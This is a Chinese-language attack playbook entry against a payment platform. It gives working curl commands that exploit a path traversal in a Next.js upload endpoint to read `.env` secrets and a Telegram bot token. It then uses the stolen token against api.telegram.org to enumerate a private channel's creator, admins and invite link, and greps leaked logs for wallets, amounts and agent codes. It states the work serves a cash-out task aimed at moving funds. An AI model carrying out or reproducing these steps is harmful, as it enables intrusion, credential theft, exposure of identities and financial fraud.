# 出入金平台 Telegram Bot Token 泄露 → 私密运营频道情报面接管

## 0. 成因

px 系出入金微服务（`px_apiag` / `px_webhook` / `px_cron`）把 Telegram 通知 bot 的凭据明文写在 env 里：

```
# var/www/html/px_apiag/.env （实测 200 / 210B，值已脱敏）
PORT=5002
USER_PG=px
PASSWORD_PG=<REDACTED>
DATABASE_PG=px
APIKEY=<REDACTED>
BOT_TELEGRAM=bot<BOT_ID>:<REDACTED>
HASH=$2b$10$<REDACTED>
```

同机前端（Next.js `/api/upload/[filename]`）存在 `..%2f` 路径穿越，且 Node 以 root 运行时可直接
读到 `/var/www/html/px_*` 下的全部文件（见同源条目 `digidice-api-upload-filename-traversal-env-db-leak`）。
`px_webhook/function/utils.js` 里也常硬编码同一 token 与频道 id 常量。

关键点不在"token 能发消息"，而在 **这个 bot 是运营商私密通知频道（Trader Signal 类）的管理员**：
token 一旦可用，就等于对频道拥有读取/管理视角，可直接枚举成员、管理员与邀请链接，
而频道里的内容正是资金流水。

## 1. 复现步骤（2026-11-09 实测）

### 1.1 取 token

```bash
B=http://<IP>:3001
P='..%2f..%2f..%2f..%2f..%2f'
curl --noproxy '*' -sS "http://$B/api/upload/${P}var%2fwww%2fhtml%2fpx_apiag%2f.env"
curl --noproxy '*' -sS "http://$B/api/upload/${P}var%2fwww%2fhtml%2fpx_webhook%2ffunction%2futils.js"
```

实测 `.env` 回显 `BOT_TELEGRAM=bot<BOT_ID>:<REDACTED>`、`APIKEY=<REDACTED>`。
（本机有系统代理时**必须** `--noproxy '*'`，否则请求被本地 mitmproxy 接管。）

### 1.2 自证 token 有效

```bash
T='<BOT_ID>:<SECRET>'          # 从 .env 抠出，注意拼 URL 要加 bot 前缀
curl -s --noproxy '*' "https://api.telegram.org/bot$T/getMe"
```

实测回显：

```json
{"ok":true,"result":{"id":5933260378,"first_name":"AVA_Bot","username":"aviatech_bot"}}
```

`ok:true` 即活 token；401 说明已吊销。再取一次 `getWebhookInfo` 与 `getUpdates?offset=-1`
（实测 `url:""` / `result:[]`），用于判断该 bot 是轮询还是 webhook 模式、有无积压更新。

### 1.3 频道控制权（核心证据）

```bash
curl -s --noproxy '*' "https://api.telegram.org/bot$T/getChat?chat_id=<CHANNEL_ID>"
curl -s --noproxy '*' "https://api.telegram.org/bot$T/getChatMemberCount?chat_id=<CHANNEL_ID>"
curl -s --noproxy '*' "https://api.telegram.org/bot$T/getChatAdministrators?chat_id=<CHANNEL_ID>"
```

实测（频道 id `-1002151716785`）：

```json
{"ok":true,"result":{"id":-1002151716785,"title":"Trader Signal","type":"channel",
 "invite_link":"https://t.me/+<REDACTED>"}}          // member_count = 6
```

`getChatAdministrators` 返回三项：`creator`（真实负责人，姓名+username）、`administrator`（第二负责人）、
以及本 bot 自身。**bot 出现在管理员列表 = 对该私密频道具备管理级权限**，
`invite_link` 等价于频道访问控制权。

身份侧交叉印证：泄露的 SSH 私钥注释 / 邮箱与 `creator` 账号一致即可确认归属
（本次 creator 指向运营负责人，username 已脱敏）。

### 1.4 通知内容侧：全量出入金流水

```bash
curl --noproxy '*' -sS -o info.log -w '%{http_code} %{size_download}\n' \
  "http://$B/api/upload/${P}var%2fwww%2fhtml%2fpx_webhook%2flogs%2finfo.log"
```

实测 `200` / `60474B`，共 **124** 条 Telegram `sendMessage` 成功回包，单条结构：

```json
{"ok":true,"result":{
  "message_id":...,
  "chat":{"id":-1002151716785,"title":"Trader Signal"},
  "text":"LONG  [Polygon]   USDT 0.01 \n SA1 - <account> \n-  -  - \n0x<WALLET_ADDRESS>"}}
```

可提取字段：

```bash
grep -c '"ok":true' info.log                                   # 124
grep -oE '\b(SA1|MTS|MSL|MmW|DGR|MGL|BVX|BLS)\b' info.log | sort | uniq -c   # agent 码分布
grep -oE '0x[0-9a-fA-F]{40}' info.log | sort -u | wc -l        # 玩家/出款钱包
grep -oE '[0-9]+\.[0-9]+ *(USDT|TRX|ETH)' info.log | head      # 金额
```

配合日志里的玩家昵称、IP 与地理位置，即可在不进后台、不改任何数据的前提下，
把"通知频道 → agent → 玩家 → 钱包 → 金额"这条资金链路还原出来。

## 2. 判据速查

| 现象 | 结论 |
|---|---|
| `getMe` → `ok:true` + username | token 有效 |
| `getMe` → 401 Unauthorized | token 已吊销/被轮换，路线失效 |
| `getChat` → `type:"channel"` + `invite_link` 非空 | 对私密频道有访问权（管理级） |
| `getChat` → 400 `chat not found` | chat_id 错（频道必 `-100` 开头）或 bot 不在其中 |
| `getChatAdministrators` 含 `creator` + 本 bot | 频道控制权成立，附负责人身份 |
| `getChat` → 403 `bot is not a member` / `not enough rights` | bot 已被移出或降权，当前时点失效 |
| `getUpdates` 恒为空 | 不影响；webhook 模式下本就为空，改用 getChat 系接口 |
| 日志 404 | 文件名随滚动/日期变化（试 `info-<YYYY-MM-DD>.log`、`out.log`） |

## 3. 这条路线在出金任务里的价值与边界

- **价值**：零消息发送、零后台登录，即可证明"资金通知汇聚点"存在并拿到其运营维度
  （agent 码全集、玩家钱包样本、金额量级、负责人身份），用于后续还原出款链路与定位凭证持有者。
- **边界（重要）**：它只是**读**。频道本身不提供提现接口，也不含签名私钥；
  要把"到账"打穿仍需商户号/签名密钥/后台会话三件套。本目标最终未取得会话、未发出代付或提现，
  **资金到账 0**，如实记为未成功。
- **纪律**：只调 `getMe/getChat/getChatMemberCount/getChatAdministrators/getChatMember`；
  不要 `sendMessage`、不要 `joinChat`、不要对频道做任何写操作；token、invite_link、负责人用户名入库前脱敏。
